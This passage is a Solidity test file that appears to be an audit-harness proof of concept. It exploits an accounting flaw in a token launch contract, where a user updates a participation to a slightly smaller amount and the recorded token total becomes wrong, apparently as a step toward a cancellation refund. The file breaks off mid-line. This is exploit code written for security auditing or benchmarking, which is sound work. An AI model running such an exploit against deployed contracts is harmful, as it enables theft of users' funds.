// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";

contract Exploit_175_L05_r1 is ExhibitHarness {
    bytes32 constant PART_USER2 = "user2part";
    bytes32 constant PART_USER1 = "user1part";
    bytes32 constant PART_USER1_NEW = "user1partnew";
    bytes32 constant USER2_ID = "user2id";
    bytes32 constant USER1_ID = "user1id";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _setPrice(2e18);

        _user2ParticipateAndCancelProbe();

        _attack();
    }

    function _setPrice(uint256 price) private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: price, isEnabled: true})
        );
    }

    function _user2ParticipateAndCancelProbe() private {
        ParticipationRequest memory req = _makeParticipateRequest(PART_USER2, USER2_ID, user2, 500e18);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user2);
        currency.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();

        CancelParticipationRequest memory cancelReq = _makeCancelRequest(PART_USER2, USER2_ID, user2);
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));
        vm.prank(user2);
        bool okBefore = _probe(
            "cancel",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (cancelReq, cancelSig))
        );
        assertTrue(okBefore, "before probe failed");
    }

    function _attack() private {
        ParticipationRequest memory req = _makeParticipateRequest(PART_USER1, USER1_ID, user1, 1000e18);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();

        UpdateParticipationRequest memory upd =
            _makeUpdateRequest(PART_USER1, PART_USER1_NEW, USER1_ID, user1, 1000e18 - 1);
        bytes memory updSig = _signRequest(abi.encode(upd));
        vm.prank(user1);
        launch.updateParticipation(upd, updSig);

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER1_ID);
        assertTrue(recorded != 1000e18 - 1, "accounting not corrupted");

        CancelParticipationRequest memory cancelReq = _makeCancelRequest(PART_USER1_NEW, USER1_ID, user1);
        bytes memory cancelSig = _